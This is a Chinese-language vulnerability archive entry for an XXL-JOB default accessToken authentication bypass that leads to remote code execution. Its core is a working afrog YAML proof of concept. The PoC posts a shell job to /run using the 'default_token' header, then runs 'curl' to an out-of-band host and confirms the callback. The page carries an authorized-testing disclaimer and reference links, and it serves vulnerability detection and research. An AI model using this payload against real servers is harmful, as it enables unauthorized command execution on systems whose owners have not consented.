---
title: 'xxl-job-default-token-bypass-rce: XXL-JOB 默认 accessToken 身份绕过漏洞'
cve: ''
severity: 高危
type: ''
vendor: xuxueli
product: XXL-JOB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xxl-job-default-token-bypass-rce.yaml
biupoc_url: https://poc.biu.life/ti/JEUMZekFQhMpt2KXtAeKnuskwxR_POeLMj9Cfb_JzpxKqPmIbWOBJNEnUowskZG2yA-sxpZKf9grCxsxPb5ttwRo_SbYOfpEF69MEQzHPtIeCo2IWnz-fZv4q-PYRAC9WaKIHuvzUQ
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8523
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/XXL-JOB-%E9%BB%98%E8%AE%A4-accessToken-%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2470145
- https://blog.csdn.net/qq_59405467/article/details/134406720
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/XXL-JOB/XXL-JOB%E9%BB%98%E8%AE%A4accessToken%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://x.threatbook.com/v5/article?threatInfoID=96052
- https://www.cnblogs.com/chm0d/p/17805168.html
- https://cn-sec.com/archives/2173530.html
- https://cloud.tencent.com/developer/article/2436352
- https://github.com/xuxueli/xxl-job/issues/3938
---

# xxl-job-default-token-bypass-rce: XXL-JOB 默认 accessToken 身份绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JEUMZekFQhMpt2KXtAeKnuskwxR_POeLMj9Cfb_JzpxKqPmIbWOBJNEnUowskZG2yA-sxpZKf9grCxsxPb5ttwRo_SbYOfpEF69MEQzHPtIeCo2IWnz-fZv4q-PYRAC9WaKIHuvzUQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XXL-JOB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XXL-JOB 默认 accessToken 身份绕过，可导致远程代码执行 (RCE) 攻击。

## PoC

```yaml
id: xxl-job-default-token-bypass-rce

info:
  name: XXL-JOB 默认 accessToken 身份绕过漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    XXL-JOB 默认 accessToken 身份绕过，可导致远程代码执行 (RCE) 攻击。
  reference:
    - https://mp.weixin.qq.com/s/vk1VYGfyE_U3O_1EoQThXw
    - https://mp.weixin.qq.com/s/KzrjRgYZHewskRzrkOUnEA
  tags: xxl-job,rce,bypass
  created: 2023/08/22

set:
  oob: oob()
  oobHTTP: oob.HTTP
  nowtime: timestamp_second(0)
  timestr: string(nowtime) + "000"
rules:
  r0:
    request:
      method: POST
      path: /run
      headers:
        XXL-JOB-ACCESS-TOKEN: default_token
        Cookie: XXL_JOB_LOGIN_IDENTITY=0
        Content-Type: application/json
      body: |
        {
        "jobId": 1,
        "executorHandler": "demoJobHandler",
        "executorParams": "demoJobHandler",
        "executorBlockStrategy": "COVER_EARLY",
        "executorTimeout": 0,
        "logId": 1,
        "logDateTime": {{timestr}},
        "glueType": "GLUE_SHELL",
        "glueSource": "curl {{oobHTTP}}",
        "glueUpdatetime": {{timestr}},
        "broadcastIndex": 0,
        "broadcastTotal": 0
        }
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_xxl-job-default-token-bypass-rce-xxl-job-默认-accesstoken-身份绕过漏洞.yaml`](../../pocs/2025/2025_xxl-job-default-token-bypass-rce-xxl-job-默认-accesstoken-身份绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xxl-job-default-token-bypass-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8523
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/XXL-JOB-%E9%BB%98%E8%AE%A4-accessToken-%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2470145
- https://blog.csdn.net/qq_59405467/article/details/134406720
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/XXL-JOB/XXL-JOB%E9%BB%98%E8%AE%A4accessToken%E8%BA%AB%E4%BB%BD%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://x.threatbook.com/v5/article?threatInfoID=96052
- https://www.cnblogs.com/chm0d/p/17805168.html
- https://cn-sec.com/archives/2173530.html
- https://cloud.tencent.com/developer/article/2436352
- https://github.com/xuxueli/xxl-job/issues/3938
